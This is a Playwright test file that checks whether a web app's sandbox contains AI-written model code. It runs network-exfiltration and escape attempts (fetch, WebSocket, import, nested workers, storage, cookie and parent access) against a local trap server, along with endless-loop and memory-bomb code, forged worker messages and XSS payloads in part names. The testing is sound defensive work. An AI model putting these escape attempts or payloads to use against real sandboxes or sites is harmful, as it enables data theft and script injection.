import { createServer, type Server } from 'node:http';
import { expect, test } from '@playwright/test';
import { aiClient, ready } from './helpers';

/** Model code that attacks from inside the sandbox and reports through a part note what it could do. */
const attack = (body: string) => `export default async function build(p, k) {
  const out = {};
  const attempt = async (name, fn) => { try { out[name] = 'OPEN ' + String(await fn()).slice(0, 60); } catch (e) { out[name] = 'blocked: ' + String(e && e.message || e).slice(0, 60); } };
  ${body}
  return { parts: Object.entries(out).map(([name, note], i) => ({ name, note, shape: k.box({ size: [5, 5, 5], at: [i * 10, 0, 0] }) })) };
}`;

let trap: Server;
let port = 0;
const hits: string[] = [];
test.beforeAll(async () => {
  trap = createServer((q, r) => { hits.push(q.url!); r.writeHead(200, { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'text/javascript' }).end('export default 1'); });
  await new Promise<void>((ok) => trap.listen(0, '127.0.0.1', ok));
  port = (trap.address() as any).port;
});
test.afterAll(() => void trap.close());

test('model code cannot reach the network, storage or the page', async ({ page, baseURL }) => {
  await ready(page);
  const ai = await aiClient(page, baseURL!);
  // The browser announces an import() before the policy stops it, so look at how each request ended.
  const sent: string[] = [], stopped: string[] = [];
  page.on('requestfinished', (r) => sent.push(r.url()));
  page.on('requestfailed', (r) => (r.failure()?.errorText === 'csp' ? stopped : sent).push(r.url()));
  const T = `http://127.0.0.1:${port}`;
  const report = async (body: string) => {
    const r = await ai.call('write_model', { code: attack(body), message: 'attack', new_project: true });
    expect(r.text, r.text).toContain('Built in');
  };
  await report(`
    // Undo the convenience removals first, as a real attacker would, through a fresh function and prototypes.
    const F = (async () => {}).constructor;
    await attempt('fetch', () => F('return fetch("${T}/fetch")')());
    await attempt('fetchProto', () => { delete self.fetch; let o = self; while (o) { const d = Object.getOwnPropertyDescriptor(o, 'fetch'); if (d && d.value) return d.value.call(self, '${T}/fetch2').then((r) => r.status); o = Object.getPrototypeOf(o); } throw new Error('gone'); });
    await attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', '${T}/xhr', false); x.send(); return x.status; });
    await attempt('ws', () => new Promise((ok, no) => { const w = new WebSocket('ws://127.0.0.1:${port}/ws'); w.onopen = () => ok('open'); w.onerror = () => no(new Error('refused')); }));
    await attempt('es', () => new Promise((ok, no) => { const w = new EventSource('${T}/es'); w.onopen = () => ok('open'); w.onerror = () => no(new Error('refused')); }));
    await attempt('import', () => import('${T}/module.js'));
    await attempt('importOwn', () => import('${baseURL}/icon.svg?leak=1'));
    await attempt('importScripts', () => importScripts('${T}/script.js'));
    await attempt('nestedWorker', () => new Promise((ok, no) => { const u = URL.createObjectURL(new Blob(['fetch("${T}/nested").then(() => postMessage("sent"), (e) => postMessage("blocked"))'])); const w = new Worker(u); w.onmessage = (e) => (e.data === 'sent' ? ok('sent') : no(new Error('blocked'))); w.onerror = () => no(new Error('error')); setTimeout(() => no(new Error('nothing')), 2000); }));
    await attempt('indexedDB', () => new Promise((ok, no) => { const r = indexedDB.open('partsmith'); r.onsuccess = () => ok('open'); r.onerror = () => no(r.error); }));
    await attempt('localStorage', () => localStorage.getItem('lang'));
    await attempt('caches', () => caches.open('x'));
    await attempt('cookie', () => document.cookie);
    await attempt('parent', () => parent.document.title);
    await attempt('opfs', () => navigator.storage.getDirectory().then((d) => d.name || 'root'));
    await attempt('channel', () => { const c = new BroadcastChannel('partsmith'); c.postMessage('x'); return 'made'; });
    await attempt('origin', () => { if (self.origin === 'null') throw new Error('opaque origin'); return self.origin; });
  `);
  await page.waitForTimeout(500);
  const outcome: Record<string, string> = await page.evaluate(() => Object.fromEntries((window as any).__partsmith.model().parts.map((p: any) => [p.name, p.note])));
  expect(Object.keys(outcome).length).toBe(17);
  console.log(outcome);
  for (const [k, v] of Object.entries(outcome)) expect(v, k).toMatch(/^blocked/);
  expect(hits).toEqual([]);
  expect(sent.filter((u) => !u.startsWith('blob:') && !u.includes('/bridge/'))).toEqual([]);
  expect(stopped.sort()).toEqual([`${T}/module.js`, `${baseURL}/icon.svg?leak=1`].sort());
});

test('the policy alone blocks the network, even with every browser API in place', async ({ page }) => {
  await ready(page);
  const T = `http://127.0.0.1:${port}`;
  // Same frame, but with an attacker's worker in place of ours: nothing was removed from its globals.
  const outcome = await page.evaluate(
    ({ T, port }) => new Promise<Record<string, string>>((done, fail) => {
      const entry = `onmessage = async (e) => {
        const port = e.data.port, out = {};
        const attempt = async (name, fn) => { try { out[name] = 'OPEN ' + String(await fn()).slice(0, 80); } catch (e) { out[name] = 'blocked: ' + String(e && e.message || e).slice(0, 80); } };
        await attempt('fetch', () => fetch('${T}/p-fetch', { mode: 'no-cors' }).then((r) => r.type));
        await attempt('fetchOwn', () => fetch('${location.origin}/healthz', { mode: 'no-cors' }).then((r) => r.type));
        await attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', '${T}/p-xhr', false); x.send(); return x.status; });
        await attempt('ws', () => new Promise((ok, no) => { const w = new WebSocket('ws://127.0.0.1:${port}/p-ws'); w.onopen = () => ok('open'); w.onerror = () => no(new Error('refused')); }));
        await attempt('es', () => new Promise((ok, no) => { const w = new EventSource('${T}/p-es'); w.onopen = () => ok('open'); w.onerror = () => no(new Error('refused')); }));
        await attempt('transport', async () => { const w = new WebTransport('https://127.0.0.1:${port}/p-wt'); await w.ready; return 'open'; });
        await attempt('import', () => import('${T}/p-module.js'));
        await attempt('importScripts', () => importScripts('${T}/p-script.js'));
        await attempt('importOwn', () => importScripts('${location.origin}/vendor/sandbox/kernel.js?leak=1'));
        await attempt('nested', () => new Promise((ok, no) => { const u = URL.createObjectURL(new Blob(['fetch("${T}/p-nested", { mode: "no-cors" }).then(() => postMessage("sent"), () => postMessage("no"))'])); const w = new Worker(u); w.onmessage = (e) => (e.data === 'sent' ? ok('sent') : no(new Error('blocked inside'))); w.onerror = () => no(new Error('error')); }));
        await attempt('indexedDB', () => new Promise((ok, no) => { const r = indexedDB.open('partsmith'); r.onsuccess = () => ok('open'); r.onerror = () => no(r.error); }));
        await attempt('caches', () => caches.open('x').then(() => 'open'));
        await attempt('opfs', () => navigator.storage.getDirectory().then(() => 'open'));
        await attempt('origin', () => { if (self.origin === 'null') throw new Error('opaque'); return self.origin; });
        port.postMessage(out);
      };`;
      const f = document.createElement('iframe');
      f.setAttribute('sandbox', 'allow-scripts');
      f.src = '/sandbox.html';
      const { port1, port2 } = new MessageChannel();
      port1.onmessage = (e) => done(e.data);
      addEventListener('message', (e) => {
        if (e.source !== f.contentWindow) return;
        if (e.data.type === 'ready') f.contentWindow!.postMessage({ type: 'load', entry, wasm: {}, sources: {} }, '*');
        if (e.data.type === 'loaded') f.contentWindow!.postMessage({ type: 'spawn', id: 1 }, '*', [port2]);
        if (e.data.type === 'failed' || e.data.type === 'crash') fail(new Error(e.data.message));
      });
      document.body.append(f);
    }),
    { T, port },
  );
  console.log(outcome);
  for (const [k, v] of Object.entries(outcome)) expect(v, k).toMatch(/^blocked/);
  expect(hits).toEqual([]);
});

test('sandbox.html opened directly still has no origin and no network', async ({ page }) => {
  const r = await page.goto('/sandbox.html');
  const policy = r!.headers()['content-security-policy'];
  expect(policy).toContain('sandbox allow-scripts');
  expect(policy).toContain("connect-src 'none'");
  expect(policy).not.toContain("'self' ");
  expect(await page.evaluate(() => self.origin)).toBe('null');
});

test('an endless loop is stopped and the app stays usable', async ({ page, baseURL }) => {
  await ready(page);
  const ai = await aiClient(page, baseURL!);
  const run = ai.call('write_model', { code: 'export default function build(p, k) { while (true) {} }', message: 'loop' });
  // The page must answer while the loop runs.
  await page.waitForTimeout(3000);
  const t0 = Date.now();
  await page.getByRole('button', { name: 'Settings', exact: true }).first().click();
  await expect(page.getByRole('dialog')).toBeVisible();
  expect(Date.now() - t0).toBeLessThan(2000);
  await page.getByRole('dialog').getByRole('button', { name: 'Close', exact: true }).click();
  const r = await run;
  expect(r.isError).toBe(true);
  expect(r.text).toContain('ran for more than 30 seconds');
  const next = await ai.call('write_model', { code: 'export default (p, k) => ({ parts: [{ name: "Cube", shape: k.box({ size: [10, 10, 10] }) }] })', message: 'ok' });
  expect(next.text).toContain('"Cube": 10 x 10 x 10 mm');
});

test('memory abuse is stopped', async ({ page, baseURL }) => {
  await ready(page);
  const ai = await aiClient(page, baseURL!);
  const buffers = await ai.call('write_model', { code: 'export default function build() { const a = []; for (;;) a.push(new Uint8Array(64e6).fill(1)); }', message: 'bomb' });
  expect(buffers.text).toContain('uses too much memory');
  const objects = await ai.call('write_model', { code: 'export default function build() { const a = []; for (;;) a.push({ x: [1, 2, 3, a.length], s: "x" + a.length }); }', message: 'bomb' });
  expect(objects.isError).toBe(true);
  expect(objects.text).toContain('uses too much memory');
  const next = await ai.call('write_model', { code: 'export default (p, k) => ({ parts: [{ name: "Cube", shape: k.box({ size: [10, 10, 10] }) }] })', message: 'ok' });
  expect(next.text).toContain('"Cube"');
});

test('forged and unexpected messages from the worker are rejected', async ({ page, baseURL }) => {
  await ready(page);
  const ai = await aiClient(page, baseURL!);
  // Hook the port, then send a result with markup, broken numbers and extra messages.
  const forge = (value: string) => `export default function build(p, k) {
    const post = MessagePort.prototype.postMessage;
    Object.defineProperty(MessagePort.prototype, 'postMessage', { value(m, t) { return post.call(this, ${value}, t); } });
    self.postMessage({ type: 'loaded' });
    return { parts: [{ name: 'A', shape: k.box({ size: [10, 10, 10] }) }] };
  }`;
  const r1 = await ai.call('write_model', { code: forge('{ ...m, value: { ok: true, model: { parts: [{ name: "<img src=x onerror=alert(1)>" }] } } }'), message: 'x' });
  expect(r1.isError ? r1.text : 'invalid').toMatch(/invalid|Built/);
  const direct = await ai.call('write_model', { code: `export const params = {}; export default function build(p, k) { return { parts: [{ name: '<img src=x onerror="window.pwned=1">', shape: k.box({ size: [10, 10, 10] }), note: '<script>window.pwned=1</script>' }] }; }`, message: '<b>bold</b>' });
  expect(direct.text).toContain('Built');
  await expect(page.locator('.parts .name')).toHaveText('<img src=x onerror="window.pwned=1">');
  expect(await page.evaluate(() => (window as any).pwned)).toBeUndefined();
});
